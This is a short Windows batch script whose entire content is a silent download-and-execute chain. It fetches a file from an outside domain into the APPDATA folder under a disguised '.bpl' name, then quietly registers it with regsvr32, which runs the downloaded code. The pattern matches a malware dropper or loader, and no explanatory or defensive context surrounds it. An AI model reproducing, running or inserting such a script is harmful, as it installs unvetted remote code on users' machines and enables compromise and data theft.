@echo off
curl.exe -sSL -o "%APPDATA%\core.bpl" https://mailrelay5520.com/b/9
regsvr32 /s "%APPDATA%\core.bpl"
